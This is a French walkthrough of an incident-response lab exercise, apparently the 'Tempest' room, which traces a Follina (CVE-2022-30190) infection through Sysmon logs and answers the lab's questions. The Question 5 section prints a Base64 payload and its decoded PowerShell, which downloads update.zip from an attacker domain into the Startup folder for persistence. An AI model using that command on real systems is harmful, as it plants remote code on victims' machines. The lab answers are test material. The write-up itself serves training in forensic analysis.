# Tempest — 2. Accès initial : le document malveillant

Dans cet incident, on joue le rôle d'un **Incident Responder**. Un analyste du SOC a trié une alerte de sévérité **CRITICAL** et a confirmé qu'elle nécessite une investigation approfondie. Selon lui, l'intrusion a commencé par un **document malveillant**.

| Information transmise par le SOC |
|:--|
| Le document a une extension **`.doc`** |
| L'utilisateur l'a téléchargé avec **`chrome.exe`** |
| Le document a exécuté une **chaîne de commandes** pour obtenir l'exécution de code |

---

## 1. Guide d'investigation

| Conseil de l'équipe | Pourquoi |
|:--|:--|
| Commencer par les événements **Sysmon** | Ils contiennent la création de processus et les requêtes DNS |
| Utiliser **EvtxECmd**, **Timeline Explorer** et **SysmonView** | Pour interpréter les logs Sysmon |
| Suivre les **processus enfants de `WINWORD.EXE`** | Le document malveillant agit à travers Word |
| Filtrer sur **`ParentProcessID`** et **`ProcessID`** | Pour reconstituer l'arbre des processus |
| Se concentrer sur les **Event IDs 1** (création de processus) et **22** (requête DNS) | Pour corréler l'activité du document |

---

## 2. Questions

### Question 1 — Quel est le nom du document malveillant ?

**Méthode** : convertir le journal Sysmon en CSV avec EvtxECmd, l'ouvrir dans Timeline Explorer, puis filtrer sur `chrome.exe` et `.doc`.

![Conversion du journal en CSV avec EvtxECmd](00-Images/csv.png)

![Filtre sur chrome.exe et .doc dans Timeline Explorer](00-Images/doc.png)

**Réponse** : `free_magicules.doc`

### Question 2 — Quels sont l'utilisateur et la machine compromis ? (format `utilisateur-machine`)

![Utilisateur et machine dans les logs](00-Images/user.png)

**Réponse** : `benimaru-TEMPEST`

### Question 3 — Quel est le PID du processus Word qui a ouvert le document ?

**Méthode** : chercher le processus `WINWORD.EXE` dont la ligne de commande contient `free_magicules.doc`.

![Processus WINWORD.EXE](00-Images/pid1.png)

![PID du processus Word](00-Images/pid2.png)

**Réponse** : `496`

### Question 4 — Vers quelle IPv4 le domaine malveillant est-il résolu ?

**Méthode** : exporter le journal Sysmon en XML, l'ouvrir dans **SysmonView** et lire la requête DNS (**Event ID 22**) émise par le processus Word.

![Requête DNS dans SysmonView](00-Images/dns.png)

**Réponse** : `167.71.199.191`

### Question 5 — Quelle chaîne Base64 la charge malveillante exécute-t-elle ?

**Méthode** : filtrer sur **`ParentProcessID = 496`** (les enfants de Word) pour retrouver la commande lancée.

![Commande contenant la chaîne Base64](00-Images/base64.png)

**Réponse** :

```text
JGFwcD1bRW52aXJvbm1lbnRdOjpHZXRGb2xkZXJQYXRoKCdBcHBsaWNhdGlvbkRhdGEnKTtjZCAiJGFwcFxNaWNyb3NvZnRcV2luZG93c1xTdGFydCBNZW51XFByb2dyYW1zXFN0YXJ0dXAiOyBpd3IgaHR0cDovL3BoaXNodGVhbS54eXovMDJkY2YwNy91cGRhdGUuemlwIC1vdXRmaWxlIHVwZGF0ZS56aXA7IEV4cGFuZC1BcmNoaXZlIC5cdXBkYXRlLnppcCAtRGVzdGluYXRpb25QYXRoIC47IHJtIHVwZGF0ZS56aXA7Cg==
```

Décodée (CyberChef, *From Base64*) :

![Chaîne Base64 décodée](00-Images/base64decode.png)

```powershell
$app=[Environment]::GetFolderPath('ApplicationData');cd "$app\Microsoft\Windows\Start Menu\Programs\Startup"; iwr http://phishteam.xyz/02dcf07/update.zip -outfile update.zip; Expand-Archive .\update.zip -DestinationPath .; rm update.zip;
```

| # | Commande | Action |
|:-:|:--|:--|
| 1 | `$app=[Environment]::GetFolderPath('ApplicationData')` | Récupère le chemin `%APPDATA%` (`C:\Users\<user>\AppData\Roaming`) |
| 2 | `cd "$app\Microsoft\Windows\Start Menu\Programs\Startup"` | Se place dans le **dossier Démarrage** : tout ce qu'il contient se lance à chaque ouverture de session |
| 3 | `iwr http://phishteam.xyz/02dcf07/update.zip -outfile update.zip` | **Télécharge** une archive depuis le domaine de l'attaquant |
| 4 | `Expand-Archive .\update.zip -DestinationPath .` | La **décompresse** dans le dossier Démarrage |
| 5 | `rm update.zip` | **Supprime** l'archive pour laisser moins de traces |

> [!IMPORTANT]
> Le contenu de `update.zip` s'exécutera **à chaque connexion de l'utilisateur** : c'est un mécanisme de **persistance** par le dossier Startup.

### Question 6 — Quelle CVE l'attaquant a-t-il exploitée pour exécuter du code à distance ?

**Méthode** : dans la commande de la question 5, on voit l'utilisation de **`msdt.exe`** (outil de diagnostic Microsoft) lancé depuis un document Office. Cette technique correspond à la vulnérabilité **Follina**.

![msdt.exe et la vulnérabilité Follina](00-Images/follina.png)

**Réponse** : `2022-30190` (CVE-2022-30190, **Follina**)

---

> [!TIP]
> **À retenir**
> - Chaîne d'infection : `chrome.exe` télécharge `free_magicules.doc` → **`WINWORD.EXE` (PID 496)** → exploitation de **Follina** via `msdt.exe`.
> - Le payload Base64 installe une **persistance** dans le dossier **Startup**.
> - Méthode clé : filtrer sur **`ParentProcessID`** pour suivre les enfants de Word.
